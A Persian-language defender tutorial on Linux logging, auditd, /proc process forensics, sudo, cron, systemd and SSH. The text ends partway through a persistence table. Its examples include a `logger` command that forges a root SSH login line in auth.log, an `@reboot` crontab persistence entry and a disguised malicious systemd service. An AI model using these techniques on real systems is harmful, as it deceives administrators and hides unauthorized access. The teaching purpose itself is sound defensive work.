# BASE-02 : Linux for defenders

> نسخه‌ها در این فصل : SRV-LNX01 با Ubuntu Server 24.04 LTS (kernel GA 6.8، OpenSSH 9.6p1، auditd 3.1.2، systemd 255، rsyslog 8.2312، sudo 1.9.15p5)، مقایسه با RHEL 9 و Rocky Linux 9، Wazuh 4.14.11، MITRE ATT&CK v20.1.
> هر جا رفتار به نسخه یا توزیع وابسته است، همان‌جا گفته شده.
> بیشتر نمونه‌لاگ‌های این فصل از اجرای واقعی همین اسکریپت‌ها روی Ubuntu 24.04 گرفته شده‌اند و فقط نام host، IPها، PIDها و زمان‌ها با lab استاندارد هماهنگ شده‌اند.
> هر نمونه‌ای که از اجرای واقعی نیست، همان‌جا گفته شده.

## 1. هدف فصل

در بیشتر شبکه‌ها، سرورهای Linux کمترین نظارت را دارند و بیشترین چیزها رویشان اجرا می‌شود: وب‌سرور، دیتابیس، container، ابزار CI.
وقتی alertی از یک سرور Linux باز می‌کنید، باید بدانید هر چیزی کجا ثبت می‌شود و کجا اصلاً ثبت نمی‌شود.
در این فصل یاد می‌گیرید لاگ‌ها را در Ubuntu و RHEL پیدا کنید، journald و rsyslog را بخوانید، auditd را برای execution و file watch تنظیم کنید، و یک process مشکوک را از داخل /proc کالبدشکافی کنید.
بعد جاهای رایج persistence را با systemctl، crontab و یک اسکریپت sweep می‌گردید.
این همان کاری است که Tier 1 در triage یک alert از SSH brute force، Tier 2 در investigation یک سرور آلوده، و Tier 3 در threat hunting و نوشتن detection روی Linux هر روز انجام می‌دهد.

## 2. مفاهیم

### 2.1 از یک مثال شروع کنیم

یک client زنگ می‌زند: «سرور از دیشب کند شده.»
روی سرور `ps` می‌زنید و این دو خط را می‌بینید:

```text
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root          63  0.0  0.0      0     0 ?        I    Dec08   0:00 [kworker/1:2-events]
root        4235 99.4  0.0   4480  3384 ?        R    03:18 194:10 [kworker/1:2]
```

هر دو شبیه kernel thread هستند.
اسم هر دو داخل کروشه است.
ولی خط دوم VSZ و RSS دارد، یعنی حافظهٔ user-space دارد.
‏kernel thread هیچ‌وقت حافظهٔ user-space ندارد.
خط دوم یک برنامهٔ عادی است که اسم خودش را شبیه kernel thread گذاشته، و سه ساعت است یک core را کامل می‌سوزاند.
این فصل برای این است که این تفاوت را ببینید، بدانید از کجا آمده، چطور برمی‌گردد، و کدام telemetry آن را از اول ثبت کرده بود.

### 2.2 Linux از نگاه مدافع

روی Linux سه منبع حقیقت دارید:

- **لاگ‌ها** : چیزی که برنامه‌ها و kernel گزارش کرده‌اند (journald، فایل‌های /var/log، audit.log).
- ‏**/proc** : وضعیت زندهٔ kernel دربارهٔ هر process. تا وقتی process زنده است، معتبرترین منبع است.
- **دیسک** : فایل‌های unit، crontab، کلیدهای SSH، binaryها. یعنی چیزی که بعد از reboot برمی‌گردد.

یک مهاجم معمولاً هر سه را دستکاری می‌کند: لاگ را پاک می‌کند، اسم process را عوض می‌کند، و persistence را در دیسک جا می‌دهد.
کار شما این است که بین این سه منبع تناقض پیدا کنید.

جریان telemetry روی SRV-LNX01 در این فصل:

```mermaid
flowchart LR
    subgraph KERNEL["kernel"]
        AUD["audit subsystem<br/>syscall rules, watches"]
        PROC["/proc<br/>live process state"]
        KMSG["kernel ring buffer"]
    end
    APPS["sshd, sudo, cron, systemd<br/>syslog() / sd_journal"] --> JD["systemd-journald<br/>/var/log/journal"]
    KMSG --> JD
    JD --> RS["rsyslog<br/>/var/log/auth.log, syslog"]
    AUD --> AUDITD["auditd<br/>/var/log/audit/audit.log"]
    JD --> AG["Wazuh agent<br/>journald reader"]
    AUDITD --> AG
    PROC --> AG2["Wazuh agent<br/>command: BASE-02-proc-triage.sh"]
    AG --> MGR["Wazuh manager<br/>10.10.10.50"]
    AG2 --> MGR
```

نکتهٔ مهم این نمودار:
‏auditd مسیر جدا از journald دارد.
اگر rsyslog نصب نباشد یا از کار بیفتد، audit.log هنوز کار می‌کند.
اگر auditd متوقف شود، journald هنوز sshd و sudo را دارد.
همین جدا بودن مسیرها به شما کمک می‌کند دستکاری را تشخیص دهید.

### 2.3 لاگ‌ها کجا هستند : Debian و Ubuntu در برابر RHEL

اولین سؤال روی هر سرور Linux این است: «این توزیع از کدام خانواده است؟»

```bash
# SRV-LNX01, any shell
cat /etc/os-release
```

فیلدهای `ID` و `ID_LIKE` خانواده را می‌گویند.
‏Ubuntu مقدار `ID=ubuntu` و `ID_LIKE=debian` دارد.
‏Rocky Linux مقدار `ID="rocky"` و `ID_LIKE="rhel centos fedora"` دارد.

| چه چیزی | ‏Debian و Ubuntu | ‏RHEL، Rocky و Alma | نکته |
|---|---|---|---|
| احراز هویت (sshd، sudo، su، PAM) | `/var/log/auth.log` | `/var/log/secure` | هر دو را rsyslog می‌نویسد. اگر rsyslog نباشد، فقط در journal است |
| پیام‌های عمومی | `/var/log/syslog` | `/var/log/messages` | ‏cron در Ubuntu هم همین‌جاست |
| ‏cron | داخل `/var/log/syslog` | `/var/log/cron` | ‏RHEL برای cron فایل جدا دارد |
| ‏kernel | `/var/log/kern.log` | داخل `/var/log/messages` | همیشه `journalctl -k` هم کار می‌کند |
| ‏auditd | `/var/log/audit/audit.log` | `/var/log/audit/audit.log` | فقط اگر auditd نصب باشد. در Ubuntu پیش‌فرض نصب نیست |
| نصب بسته‌ها | ‏`/var/log/dpkg.log` و `/var/log/apt/history.log` | ‏`/var/log/dnf.rpm.log` و `dnf history` | برای پیدا کردن ابزارهای نصب‌شده توسط مهاجم |
| ‏login موفق و ناموفق | ‏`/var/log/wtmp` و `/var/log/btmp` با `last` و `lastb` | همان | در Debian 13 دستور last دیگر در util-linux نیست. جایگزینش wtmpdb است |
| ‏journal دائمی | پوشهٔ `/var/log/journal` وجود دارد، پس journal بعد از reboot می‌ماند | این پوشه پیش‌فرض ساخته نمی‌شود، پس journal فقط در `/run/log/journal` است و با reboot پاک می‌شود | روی RHEL معمولاً rsyslog جای آن را پر می‌کند |

چند تغییر نسخه‌ای که باید بدانید:

- ‏**Debian 12 (bookworm) و بعد** : rsyslog دیگر پیش‌فرض نصب نمی‌شود.
  پس روی Debian تازه‌نصب `/var/log/auth.log` وجود ندارد و همه چیز فقط در journal است.
  این را در release note رسمی Debian 12 چک کردم.
- ‏**Ubuntu 24.04** : rsyslog هنوز نصب است و auth.log را می‌نویسد.
  فرمت زمان در فایل‌ها RFC 3339 با دقت میکروثانیه است، مثل `2026-12-10T03:12:07.368526+00:00`، نه فرمت قدیمی `Dec 10 03:12:07`.
- ‏**Debian 13 (trixie)** : `last` و `lastb` دیگر در util-linux نیستند.
  جایگزین‌ها wtmpdb و lastlog2 هستند و فایل‌های قدیمی wtmp بعد از 2038 قابل استفاده نیستند.
  این را از release note رسمی trixie چک کردم.
- ‏**Ubuntu 26.04** : sudo-rs پیش‌فرض است و OpenSSH 10.2 دارد.
  من فرمت لاگ sudo-rs را تست نکرده‌ام.
  قبل از اعتماد به ruleهای sudo در SIEM، روی همان نسخه یک sudo بزنید و خط لاگ را ببینید.

### 2.4 journald

‏journald همهٔ پیام‌ها را در فایل‌های باینری journal نگه می‌دارد.
هر entry یک مجموعه field است، نه یک خط متن.
این مهم‌ترین تفاوت آن با فایل‌های متنی است.

دو نوع field دارید:

- ‏**fieldهای trusted (با underscore شروع می‌شوند)** : `_PID`، `_UID`، `_COMM`، `_EXE`، `_CMDLINE`، `_SYSTEMD_UNIT`، `_HOSTNAME`، `_TRANSPORT`.
  این‌ها را خود journald از kernel می‌گیرد و فرستنده نمی‌تواند جعلشان کند.
- ‏**fieldهای client** : `MESSAGE`، `SYSLOG_IDENTIFIER`، `PRIORITY`، `SYSLOG_FACILITY`.
  این‌ها را خود برنامه می‌فرستد و هر برنامه‌ای می‌تواند هر چیزی بفرستد.

چرا مهم است؟
در lab این را تست کردم: یک user عادی با `logger -p auth.info -t sshd --id=4445 "Accepted password for root from 203.0.113.8 port 50001 ssh2"` خطی در auth.log می‌سازد که دقیقاً شبیه login واقعی root است.
در auth.log فرقی دیده نمی‌شود.
در journal با `-o verbose` فرق دیده می‌شود: `_COMM=logger` و `_EXE=/usr/bin/logger` به جای `_COMM=sshd`.

گزینه‌های مهم journalctl:

| گزینه | کار | مثال |
|---|---|---|
| `-u UNIT` | فقط پیام‌های یک unit (روی `_SYSTEMD_UNIT`) | ‏`journalctl -u ssh` در Ubuntu، `journalctl -u sshd` در RHEL |
| `-t ID` | فقط یک SYSLOG_IDENTIFIER | `journalctl -t sshd -t sshd-session` |
| `FIELD=value` | فیلتر دقیق روی هر field | `journalctl _COMM=sudo` |
| ‏`--since` و `--until` | بازهٔ زمانی، به وقت محلی سیستم مگر `UTC` بنویسید | `--since "2026-12-10 03:10:00 UTC"` |
| ‏`-b` و `--list-boots` | فقط boot فعلی یا یک boot قبلی | `journalctl -b -1` |
| `-k` | فقط پیام‌های kernel | `journalctl -k -b` |
| `-p` | حداقل priority | `journalctl -p warning -b` |
| `-o verbose` | همهٔ fieldها | برای اثبات منبع واقعی یک خط |
| `-o json` | خروجی ماشینی، یک JSON در هر خط | برای grep و jq |
| `--utc` | نمایش زمان به UTC | برای گزارش و تطبیق با SIEM |
| `--disk-usage` | حجم journal | تا کجا عقب می‌رود؟ |

ماندگاری journal با `Storage=` در `/etc/systemd/journald.conf` تعیین می‌شود.
پیش‌فرض `auto` است: اگر پوشهٔ `/var/log/journal` وجود داشته باشد، journal روی دیسک می‌ماند، وگرنه فقط در `/run/log/journal` در RAM است.
روی Ubuntu 24.04 این پوشه وجود دارد.
روی RHEL 9 طبق مستند Red Hat این پوشه پیش‌فرض ساخته نمی‌شود.

### 2.5 rsyslog

‏rsyslog پیام‌ها را بر اساس facility و severity در فایل‌ها می‌نویسد یا به جای دیگری forward می‌کند.

- ‏**facility** : منبع پیام. `auth` و `authpriv` برای احراز هویت، `cron`، `kern`، `daemon`، `local0` تا `local7`.
- ‏**severity** : از `emerg` (0) تا `debug` (7).

قوانین Ubuntu در `/etc/rsyslog.d/50-default.conf` هستند:

```text
auth,authpriv.*			/var/log/auth.log
*.*;auth,authpriv.none		-/var/log/syslog
kern.*				-/var/log/kern.log
```

قوانین RHEL 9 در `/etc/rsyslog.conf` هستند:

```text
*.info;mail.none;authpriv.none;cron.none   /var/log/messages
authpriv.*                                 /var/log/secure
cron.*                                     /var/log/cron
```

نسخهٔ RHEL را از فایل rsyslog.conf در repo رسمی CentOS Stream 9 چک کردم.
‏RHEL پیام‌ها را با ماژول `imjournal` از journal می‌خواند.
‏Ubuntu با `imuxsock` از socket می‌گیرد.

از نگاه SOC، rsyslog دو کاربرد دارد:
فایل متنی برای ابزارهای قدیمی، و forward کردن به SIEM یا log server با `omfwd`.
در این lab از Wazuh agent استفاده می‌کنیم و forward با rsyslog را در فصل‌های log pipeline می‌بینیم.

### 2.6 auditd

‏journald و rsyslog فقط چیزی را دارند که برنامه‌ها گزارش کنند.
‏sshd می‌گوید چه کسی login کرد، ولی نمی‌گوید بعد از login چه دستوری اجرا شد.
‏auditd این شکاف را پر می‌کند: kernel هر syscall را که با یک rule بخواند ثبت می‌کند، مستقل از اینکه برنامه بخواهد یا نه.

اجزا:

- ‏**kernel audit subsystem** : ruleها را در kernel نگه می‌دارد و eventها را تولید می‌کند.
- ‏**auditd** : daemonی که eventها را از kernel می‌گیرد و در `/var/log/audit/audit.log` می‌نویسد.
- ‏**auditctl** : ruleها را در kernel load یا حذف می‌کند و وضعیت را نشان می‌دهد.
- ‏**augenrules** : همهٔ فایل‌های `/etc/audit/rules.d/*.rules` را به ترتیب طبیعی اسم کنار هم می‌گذارد، در `/etc/audit/audit.rules` می‌نویسد و load می‌کند.
- ‏**ausearch و aureport** : جست‌وجو و گزارش روی audit.log.

سه نوع rule دارید:

- ‏**control** : مثل `-b 8192` (اندازهٔ buffer)، `-f 1` (رفتار هنگام خطا)، `-e 2` (قفل کردن ruleها تا reboot).
- ‏**file watch** : `-w /etc/cron.d/ -p wa -k base02_cron`.
  ‏`-p` نوع دسترسی است: r خواندن، w نوشتن، x اجرا، a تغییر attribute.
  روی پوشه بازگشتی است.
- ‏**syscall** : `-a always,exit -F arch=b64 -S execve,execveat -F key=base02_exec`.
  ‏`arch=b64` و `arch=b32` جدا لازم‌اند، چون یک برنامهٔ 32 بیتی با syscallهای دیگری execve می‌کند.

مفهوم کلیدی auditd همان **auid** است (audit uid یا loginuid).
وقتی کاربری login می‌کند، PAM با ماژول pam_loginuid شناسهٔ او را روی process می‌گذارد.
این مقدار با sudo و su عوض نمی‌شود.
پس اگر deploy با sudo به root برسد، `uid=root` می‌شود ولی `auid=deploy` می‌ماند.
فیلد `ses` هم شمارهٔ session است و همهٔ کارهای یک login را به هم وصل می‌کند.
‏processهایی که systemd مستقیماً اجرا می‌کند هیچ loginی پشتشان نیست، پس `auid=unset` (عدد 4294967295) دارند.

یک event در audit.log چند record با یک شناسه است.
شناسه همان عدد بعد از `:` در `msg=audit(1796872722.684:48251)` است.
عدد قبل از `:` زمان به ثانیه از epoch است.

| record | چه دارد |
|---|---|
| SYSCALL | ‏syscall، نتیجه، ppid، pid، auid، uid، euid، ses، tty، comm، exe و key |
| EXECVE | ‏argc و argumentها (a0، a1،...) |
| CWD | پوشهٔ جاری |
| PATH | هر فایلی که syscall لمس کرده، با inode، mode، owner و nametype (CREATE، DELETE، NORMAL، PARENT) |
| PROCTITLE | ‏command line کامل process، گاهی به‌صورت hex |
| BPRM_FCAPS | تغییر capabilityها هنگام اجرای برنامه به‌عنوان root |
| CONFIG_CHANGE | تغییر ruleها یا وضعیت audit |
| ‏USER_AUTH، USER_ACCT، USER_START، CRED_ACQ، USER_LOGIN | ‏recordهایی که PAM در login و sudo می‌فرستد |

دو قاعدهٔ رفتاری که از تست در lab درآمد و در مستندات ساده دیده نمی‌شود:

- ‏**اولین rule که match شود برنده است** : هر event فقط key همان rule اول را می‌گیرد.
  وقتی rule عمومی execve را بالای `-w /usr/bin/chattr -p x` گذاشتم، اجرای chattr فقط با key عمومی ثبت شد و watch مربوط به chattr هیچ‌وقت fire نکرد.
  برای همین در `BASE-02/BASE-02-audit.rules` ruleهای اجرای ابزار خاص بالای rule عمومی هستند.
- ‏**watch روی پوشه‌ای که parent آن وجود ندارد load نمی‌شود** : و بدون `-c`، auditctl در اولین خطا متوقف می‌شود و همهٔ ruleهای بعدی بی‌صدا load نمی‌شوند.
  ‏watch روی فایل یا پوشه‌ای که هنوز وجود ندارد ولی parent آن هست مشکلی ندارد.

تفاوت‌های توزیع:

- ‏**بسته** : Ubuntu و Debian بستهٔ `auditd`، RHEL بستهٔ `audit` (معمولاً پیش‌فرض نصب است).
- ‏**restart** : در unit بالادستی auditd گزینهٔ `RefuseManualStop=yes` هست و RHEL همان را دارد.
  پس روی RHEL باید `service auditd restart` بزنید، نه systemctl.
  مستند RHEL 9 دلیلش را ثبت درست auid می‌گوید.
  ‏unit مربوط به Ubuntu 24.04 این گزینه را ندارد و systemctl کار می‌کند (روی بستهٔ 1:3.1.2-2.1ubuntu0.1 چک کردم).
  روی هر دو، برای load دوبارهٔ ruleها `augenrules --load` کافی است.
- ‏**ruleهای پیش‌فرض** : هر دو فقط تنظیمات پایه دارند (`-D`، `-b 8192`، `--backlog_wait_time 60000`، `-f 1`).
  یعنی auditd تازه‌نصب تقریباً هیچ چیز مفیدی ثبت نمی‌کند تا خودتان rule بدهید.
- ‏**فرمت** : پیش‌فرض `log_format = ENRICHED` است.
  در این حالت بعد از هر record یک کاراکتر نامرئی 0x1d و نسخهٔ متنی fieldها می‌آید، مثل `AUID="deploy" UID="root"`.
  ‏`ausearch -i` همین را خوانا نشان می‌دهد، حتی اگر لاگ را روی ماشین دیگری بخوانید.

### 2.7 Process و /proc

هر process زنده یک پوشه در `/proc/PID/` دارد.
این‌ها مهم‌ترین فایل‌ها برای investigation هستند:

| مسیر | چه دارد | قابل جعل توسط خود process؟ |
|---|---|---|
| `/proc/PID/exe` | ‏symlink به فایل اجرایی که kernel map کرده. اگر فایل پاک شده باشد، آخرش ` (deleted)` می‌آید | خیر |
| `/proc/PID/comm` | اسم کوتاه process، حداکثر 15 کاراکتر. پیش‌فرض اسم فایل اجرایی | بله، با prctl |
| `/proc/PID/cmdline` | ‏argv با جداکنندهٔ NUL. همان چیزی که ps در ستون COMMAND نشان می‌دهد | بله، argv[0] هنگام exec و کل آن بعداً |
| `/proc/PID/status` | ‏Name، State، PPid، Uid، Gid، Threads و... | ‏Name همان comm است |
| `/proc/PID/cwd` | پوشهٔ جاری | خیر |
| `/proc/PID/environ` | ‏environment هنگام شروع، شامل SUDO_USER، SSH_CONNECTION، INVOCATION_ID | محتوای اولیه از والد می‌آید |
| `/proc/PID/fd/` | ‏file descriptorهای باز: فایل‌ها، socketها، pipeها | خیر |
| `/proc/PID/maps` | فایل‌هایی که در حافظه map شده‌اند | خیر |
| `/proc/PID/cgroup` | ‏cgroup، که در systemd یعنی unit یا scope صاحب process | فقط با دسترسی root |
| ‏`/proc/PID/loginuid` و `sessionid` | همان auid و ses مربوط به auditd | ‏loginuid با `--loginuid-immutable` قفل می‌شود |
| `/proc/PID/stat` | ‏فیلد 22 زمان شروع بر حسب clock tick از boot، فیلد 9 flagها | خیر |

سه اسم مختلف برای یک process دارید و این سه می‌توانند با هم فرق کنند:

- ‏**exe** : حقیقت kernel. مسیر واقعی فایل.
- ‏**comm** : اسمی که ps در `-o comm` نشان می‌دهد. پیش‌فرض اسم فایل است، بریده‌شده در 15 کاراکتر.
- ‏**argv[0]** : اولین آرگومان. هر کسی که process را می‌سازد می‌تواند هر چیزی بگذارد.

در lab، miner شبیه‌سازی‌شده این سه را داشت:

```text
exe     -> /dev/shm/kswapd0 (deleted)
comm    =  kswapd0
argv[0] =  [kworker/1:2]
```

‏`ps aux` ستون COMMAND را از cmdline می‌سازد، پس `[kworker/1:2]` نشان می‌دهد.
‏`ps -o comm` اسم `kswapd0` را نشان می‌دهد.
و `ls -l /proc/PID/exe` حقیقت را می‌گوید.

‏**kernel thread واقعی در برابر جعلی** :

| ویژگی | ‏kernel thread واقعی | ‏process جعلی |
|---|---|---|
| ‏PPID | ‏2 (kthreadd)، یا خود PID 2 | معمولاً 1 یا یک shell |
| `/proc/PID/exe` | خواندنش خطا می‌دهد (No such file or directory) | به یک فایل اشاره می‌کند |
| `/proc/PID/cmdline` | خالی است. ps اسم را خودش داخل کروشه می‌گذارد | کروشه داخل خود argv است |
| ‏VSZ و RSS در ps | 0 | بیشتر از صفر |
| ‏flag مربوط به PF_KTHREAD (0x00200000) در فیلد 9 از stat | روشن | خاموش |
| ‏cgroup | ریشه | یک service، scope یا cron.service |

روی kernel 6.18 که در محیط تست داشتم، `/proc/PID/status` یک خط `Kthread: 1` هم داشت.
مطمئن نیستم این خط روی kernel 6.8 مربوط به Ubuntu 24.04 هم باشد، پس به آن تکیه نکنید و از معیارهای جدول استفاده کنید.

یک نکته دربارهٔ اسم‌ها:
‏kswapd0 هم یک kernel thread واقعی است.
پس `pgrep kswapd0` روی هر سرور سالمی هم چیزی پیدا می‌کند.
در lab دقیقاً همین اتفاق افتاد: `[kswapd0]` با PID 60 و PPID 2 واقعی بود و miner جعلی با comm برابر kswapd0 کنارش.

**فایل اجرایی پاک‌شده** :
وقتی برنامه‌ای اجرا می‌شود و بعد فایلش پاک می‌شود، kernel هنوز inode را نگه می‌دارد.
‏`/proc/PID/exe` آخرش ` (deleted)` دارد ولی هنوز قابل خواندن است.
پس می‌توانید binary را با `cp /proc/PID/exe /root/ir/recovered.bin` بازیابی کنید.
وقتی process را kill کنید، این فرصت برای همیشه از بین می‌رود.

یک استثنای رایج: مسیرهایی مثل `/memfd:name (deleted)` از `memfd_create` می‌آیند.
بعضی runtimeهای قانونی هم از آن استفاده می‌کنند، ولی اجرای مستقیم از memfd یک روش شناخته‌شدهٔ fileless هم هست.
هر دو را باید بررسی کنید.

### 2.8 کاربرها، گروه‌ها و sudo

- ‏**/etc/passwd** : کاربرها، UID، home و shell.
  هر حسابی با UID 0 معادل root است، اسمش هر چه باشد.
- ‏**/etc/shadow** : hash رمزها.
  فیلد دوم خالی یعنی login بدون رمز.
  فیلد سوم روز آخرین تغییر رمز از 1970 است.
- ‏**/etc/group** : عضویت در گروه‌ها.
  در Debian و Ubuntu گروه `sudo` و در RHEL گروه `wheel` حق sudo دارد.
- ‏**/etc/sudoers و /etc/sudoers.d/** : قوانین sudo.
  ‏`NOPASSWD` یعنی بدون رمز.
  یک خط مثل `deploy ALL=(ALL) NOPASSWD: ALL` یعنی هر کس رمز deploy را بداند، root است.

در Ubuntu، UID کاربرهای عادی از 1000 شروع می‌شود (`UID_MIN` در `/etc/login.defs`).
حساب‌های سیستمی زیر 1000 هستند و نباید shell داشته باشند.

خط لاگ sudo در Ubuntu 24.04، وقتی دستور بدون terminal اجرا شود (مثلاً از `ssh host 'sudo ...'`):

```text
2026-12-10T03:18:42.655890+00:00 srv-lnx01 sudo:   deploy : PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash -s -- --install
```

وقتی terminal باشد، قبل از PWD یک بخش `TTY=pts/0 ;` هم می‌آید.

- ‏**deploy** : کاربری که sudo زده (همان چیزی که Wazuh در srcuser می‌گذارد).
- ‏**PWD** : پوشهٔ جاری.
- ‏**USER=root** : کاربری که دستور به نام او اجرا شد.
- ‏**COMMAND** : مسیر کامل و argumentها.
  ‏sudo مسیر را resolve می‌کند، پس `bash` به `/usr/bin/bash` تبدیل شده.

‏`sudo -l` در این نسخه هیچ خطی در auth.log نساخت.
پس «مهاجم sudo -l زد تا دسترسی‌هایش را ببیند» را از auth.log نمی‌بینید.
از auditd می‌بینید، چون execve آن با `a0=sudo a1=-l` ثبت می‌شود.

### 2.9 cron و at

‏cron هر دقیقه crontabها را می‌خواند و دستورها را در زمان مقرر اجرا می‌کند.

| محل | ‏Debian و Ubuntu | ‏RHEL | ساختار |
|---|---|---|---|
| ‏crontab کاربرها | `/var/spool/cron/crontabs/<user>` | `/var/spool/cron/<user>` | پنج فیلد زمان و دستور، بدون فیلد user |
| ‏crontab سیستمی | `/etc/crontab` | `/etc/crontab` | پنج فیلد زمان، user، دستور |
| فایل‌های drop-in | `/etc/cron.d/*` | `/etc/cron.d/*` | مثل /etc/crontab |
| پوشه‌های دوره‌ای | ‏`/etc/cron.hourly`، `daily`، `weekly`، `monthly` | همان | اسکریپت اجرایی |
| ‏at | `/var/spool/cron/atjobs/` | `/var/spool/at/` | اجرای یک‌باره |
| ‏service | `cron.service` | ‏`crond.service` (بستهٔ cronie) | – |
| لاگ اجرا | ‏`/var/log/syslog` و journal | ‏`/var/log/cron` و journal | – |

خط واقعی اجرای یک job در Ubuntu 24.04:

```text
2026-12-10T03:20:01.849986+00:00 srv-lnx01 CRON[4301]: (root) CMD (/usr/lib/systemd/systemd-network-check --once >/dev/null 2>&1)
```

و وقتی کسی با `crontab -` یا `crontab -e` یک crontab را عوض کند:

```text
2026-12-10T03:18:43.712436+00:00 srv-lnx01 crontab[4241]: (root) REPLACE (root)
```

‏`(root) REPLACE (root)` یعنی کاربر root، crontab مربوط به root را جایگزین کرد.
اگر deploy با sudo این کار را کند، باز هم root نوشته می‌شود.
برای فهمیدن اینکه واقعاً چه کسی بوده، auid را در auditd ببینید.

شکل crontab را حفظ باشید:

```text
# m   h  dom mon dow  command
*/10  *  *   *   *    /usr/lib/systemd/systemd-network-check --once >/dev/null 2>&1
@reboot               /var/tmp/.x/run.sh
```

‏`@reboot` در crontab کاربر یکی از پرکاربردترین روش‌های persistence است، چون نیازی به root ندارد.

### 2.10 systemd unitها

‏systemd همهٔ serviceها را با فایل unit تعریف می‌کند.
ترتیب اولویت مسیرها برای system unitها (اولی برنده است):

1. ‏`/etc/systemd/system/` : تنظیمات admin. بیشتر persistenceها این‌جا هستند.
2. ‏`/run/systemd/system/` : موقت، با reboot پاک می‌شود.
3. ‏`/usr/lib/systemd/system/` : unitهای بسته‌ها. روی Debian قدیمی‌تر `/lib/systemd/system/`.

‏unitهای کاربر در `~/.config/systemd/user/` هستند و بدون root ساخته می‌شوند.
اگر برای آن کاربر lingering فعال باشد (`loginctl enable-linger`)، بدون login هم اجرا می‌شوند.

مفاهیم مهم:

- ‏**enable** : یعنی یک symlink در `/etc/systemd/system/<target>.wants/`.
  ‏`systemctl enable` فایلی نمی‌نویسد، فقط link می‌سازد.
- ‏**drop-in** : فایل `*.conf` در `/etc/systemd/system/<unit>.d/`.
  می‌تواند ExecStart یک service قانونی را عوض کند بدون اینکه خود فایل unit تغییر کند.
- ‏**timer** : جایگزین cron در systemd (T1053.006).
- ‏**generator** : برنامه‌هایی در `/etc/systemd/system-generators/` که در هر boot و هر daemon-reload اجرا می‌شوند و unit می‌سازند.
  کمتر دیده می‌شود ولی خیلی مخفی است.
- ‏**cgroup** : systemd هر process را در cgroup مربوط به unit خودش نگه می‌دارد.
  پس حتی اگر process اسمش را عوض کند یا PPID آن 1 شود، `systemctl status <PID>` و `/proc/PID/cgroup` می‌گویند مال کدام unit است.

یک service مخرب معمولاً این شکل را دارد:

```ini
[Unit]
Description=Network Connectivity Check
After=network-online.target

[Service]
Type=simple
ExecStart=/usr/lib/systemd/systemd-network-check
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target
```

اسم و description قانونی به نظر می‌رسند.
‏`Restart=always` یعنی اگر kill کنید، 30 ثانیه بعد برمی‌گردد.
مهم‌ترین سؤال: آیا این فایل و ExecStart آن مال یک بسته هستند؟

```bash
# SRV-LNX01, root shell (Ubuntu)
dpkg-query -S /etc/systemd/system/systemd-network-check.service
dpkg-query -S /usr/lib/systemd/systemd-network-check
# RHEL
rpm -qf /usr/lib/systemd/systemd-network-check
```

اگر هیچ بسته‌ای صاحبش نباشد، dpkg-query می‌گوید `no path found matching pattern` و rpm می‌گوید `is not owned by any package`.

یک دام روی Ubuntu 24.04:
به خاطر usr-merge، بعضی بسته‌ها فایل‌هایشان را با مسیر `/lib/...` ثبت کرده‌اند ولی روی دیسک در `/usr/lib/...` هستند.
اگر dpkg-query برای `/usr/lib/systemd/system/x.service` چیزی پیدا نکرد، `/lib/systemd/system/x.service` را هم امتحان کنید.
اسکریپت‌های این فصل هر دو را امتحان می‌کنند.

### 2.11 SSH

اسم service فرق دارد:

- ‏**Ubuntu و Debian** : `ssh.service`.
  در Ubuntu 24.04 یک alias با اسم `sshd.service` هم دارد.
  از Ubuntu 22.10 به بعد، پیش‌فرض socket activation است: پورت 22 را systemd با `ssh.socket` باز نگه می‌دارد و sshd را با اولین اتصال اجرا می‌کند.
  در نتیجه `ss -tlnp` روی پورت 22 ممکن است `systemd` با PID 1 را نشان دهد، نه sshd.
- ‏**RHEL** : `sshd.service`، بدون socket activation.

برای خواندن لاگ‌های SSH:
در Ubuntu از `journalctl -u ssh` و در RHEL از `journalctl -u sshd` استفاده کنید.
راه مستقل از توزیع `journalctl -t sshd` است.

**تغییر OpenSSH 9.8 (از جولای 2024)** :
‏sshd به دو binary تقسیم شد: `sshd` که listen می‌کند و `sshd-session` که هر اتصال را جلو می‌برد.
طبق release note رسمی، بعضی پیام‌ها حالا با اسم `sshd-session` ثبت می‌شوند.
پس روی Debian 13، Ubuntu 26.04 (OpenSSH 10.2) و هر سیستم با OpenSSH 9.8 به بعد، فیلتر `-t sshd` بخشی از لاگ‌ها را از دست می‌دهد.
فیلتر درست: `journalctl -t sshd -t sshd-session`.
‏decoder مربوط به sshd در Wazuh 4.14.11 با `<program_name>^sshd</program_name>` تعریف شده، یعنی با prefix کار می‌کند و `sshd-session` را هم می‌گیرد (از سورس ruleset چک کردم).
‏OpenSSH 9.8 همچنین `PerSourcePenalties` را پیش‌فرض روشن کرد که IPهای brute-force را موقتاً رد می‌کند.
روی Ubuntu 24.04 با OpenSSH 9.6 این قابلیت نیست.

پیکربندی:

- ‏`/etc/ssh/sshd_config` در Ubuntu 24.04 در خط 12 این را دارد: `Include /etc/ssh/sshd_config.d/*.conf`.
- قانون sshd این است: **برای هر keyword، اولین مقدار برنده است**.
  چون Include بالای فایل است، هر چیزی در `sshd_config.d` بر خود sshd_config غلبه می‌کند.
- ‏`sshd -T` تنظیمات نهایی را نشان می‌دهد و تنها منبع قابل اعتماد است.

```bash
# SRV-LNX01, root shell
sshd -T | grep -E '^(passwordauthentication|permitrootlogin|authorizedkeysfile|maxauthtries|loglevel) '
```

خروجی پیش‌فرض روی Ubuntu 24.04:

```text
maxauthtries 6
permitrootlogin without-password
passwordauthentication yes
loglevel INFO
authorizedkeysfile .ssh/authorized_keys .ssh/authorized_keys2
```

‏`without-password` همان `prohibit-password` است: root فقط با کلید.
‏`authorized_keys2` هنوز پیش‌فرض خوانده می‌شود و خیلی‌ها فراموشش می‌کنند.

یک خط در authorized_keys می‌تواند option داشته باشد:

```text
command="/usr/local/bin/backup.sh",from="10.10.10.0/24",no-pty ssh-ed25519 AAAAC3Nza... backup@srv-backup
```

‏`command=` دستوری است که هنگام login با این کلید اجرا می‌شود.
‏comment آخر خط (`backup@srv-backup`) آزاد است و هیچ ارزش امنیتی ندارد.
مهاجم معمولاً یک comment قانونی‌نما می‌گذارد.

### 2.12 جاهای رایج persistence

| محل | ‏ATT&CK v20.1 | ‏root لازم است؟ | چطور ببینید | ‏telemetry |
|---|---|---|---|---|
| ‏systemd service در `/etc/systemd/system` | T1543.002 | بله | ‏`systemctl list-unit-files --state=enabled` و `systemctl cat` | ‏auditd watch، FIM، journal (`Started ...`) |
| ‏systemd user unit در `~/.config/systemd/user` | T1543.002 | خیر | `ls -la /home/*/.config/systemd/user/` | ‏FIM با wildcard |
| ‏systemd timer | T1053.006 | برای system بله | `systemctl list-timers --all` | ‏auditd watch، journal |
